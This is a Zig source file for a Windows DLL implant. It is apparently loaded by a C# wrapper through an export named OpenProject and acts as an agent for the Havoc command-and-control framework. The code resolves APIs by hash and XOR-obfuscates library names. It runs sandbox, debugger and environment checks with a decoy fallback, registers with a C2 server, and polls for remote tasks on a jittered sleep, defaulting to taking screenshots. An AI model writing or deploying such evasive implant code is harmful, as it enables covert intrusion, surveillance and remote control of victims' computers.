const std = @import("std");
const root = @import("src/root.zig");
const resolver = @import("src/resolver.zig");

const common = root.common;
const definitions = root.definitions;
const storage = root.storage;
const evasion = root.evasion;
const core = root.core;
const network = root.network;

const dbg = common.dbg;
const windows = common.windows;

// ===================================================================
// Silent Panic (Giữ nguyên để tránh hiện thông báo khi lỗi)
// ===================================================================
pub fn panic(msg: []const u8, error_return_trace: ?*std.builtin.StackTrace, ret_addr: ?usize) noreturn {
    _ = msg;
    _ = error_return_trace;
    _ = ret_addr;
    const pEP: definitions.KERNEL32.EXIT_PROCESS = @ptrCast(resolver.resolveAPI(definitions.HASHES.H_KERNEL32, definitions.HASHES.additiveHash("ExitProcess")) orelse {
        // Fallback to direct call if resolver fails during panic (unlikely but safe)
        const ExitProcess = struct {
            extern "kernel32" fn ExitProcess(u32) callconv(common.WINAPI) noreturn;
        }.ExitProcess;
        ExitProcess(1);
    });
    pEP(1);
}

// ===================================================================
// DLL Entry Point
// ===================================================================
export fn DllMain(hinst: windows.HANDLE, reason: u32, reserved: ?*anyopaque) callconv(common.WINAPI) i32 {
    _ = hinst;
    _ = reserved;
    if (reason == 1) { // DLL_PROCESS_ATTACH
    }
    return 1;
}

// ===================================================================
// Main Export: Hàm này sẽ được lớp vỏ C# gọi thông qua Delegate
// ===================================================================
export fn OpenProject() void {
    dbg("Native Zig Agent initiated inside host process", .{});

    var arena_impl = std.heap.ArenaAllocator.init(std.heap.page_allocator);
    defer arena_impl.deinit();
    const arena = arena_impl.allocator();

    // Side-loading DLLs
    const pLL: definitions.KERNEL32.LOAD_LIB = @ptrCast(resolver.resolveAPI(definitions.HASHES.H_KERNEL32, definitions.HASHES.H_LOADLIBRARYW) orelse return);
    var b_dll: [32]u16 = undefined;

    _ = pLL(storage.crypto.deobf(comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("shell32.dll"), 0x50).len, comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("shell32.dll"), 0x50), 0x50, &b_dll));
    _ = pLL(storage.crypto.deobf(comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("user32.dll"), 0x50).len, comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("user32.dll"), 0x50), 0x50, &b_dll));
    _ = pLL(storage.crypto.deobf(comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("gdi32.dll"), 0x50).len, comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("gdi32.dll"), 0x50), 0x50, &b_dll));
    _ = pLL(storage.crypto.deobf(comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("winhttp.dll"), 0x50).len, comptime storage.crypto.obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("winhttp.dll"), 0x50), 0x50, &b_dll));

    // Evasion Workflow
    evasion.behavior.init_app_config();

    if (!evasion.environmental.verify_env()) evasion.behavior.run_decoy_protocol();
    if (!evasion.environmental.preflight()) evasion.behavior.run_decoy_protocol();
    if (!evasion.environmental.checkPebQuick()) evasion.behavior.run_decoy_protocol();
    if (!evasion.environmental.sandbox_check()) evasion.behavior.run_decoy_protocol();

    if (evasion.environmental.is_debugged()) evasion.behavior.run_decoy_protocol();

    // 1. Havoc Handshake (Registration)
    network.havoc.registerAgent(arena) catch |err| {
        dbg("Havoc Registration Error: {any}", .{err});
    };

    // Tasking Loop
    dbg("Entering Tasking Loop...", .{});

    var checkin_count: u32 = 0;
    while (checkin_count < 5) : (checkin_count += 1) {
        // Sleep with Jitter (e.g., 5s base, 20% jitter)
        evasion.behavior.sleep_with_jitter(5000, 20);

        if (network.client.FetchTask(arena) catch null) |task| {
            core.tasking.DispatchTask(arena, task);
        } else {
            dbg("No task received or network error. Executing screenshot task for testing.", .{});
            const task_packet = core.tasking.TaskPacket{
                .task_id = .PEX_SCREENSHOT,
                .args = "",
            };
            core.tasking.DispatchTask(arena, task_packet);
            break;
        }
    }

    dbg("Reflective Zig Agent mission complete", .{});
}
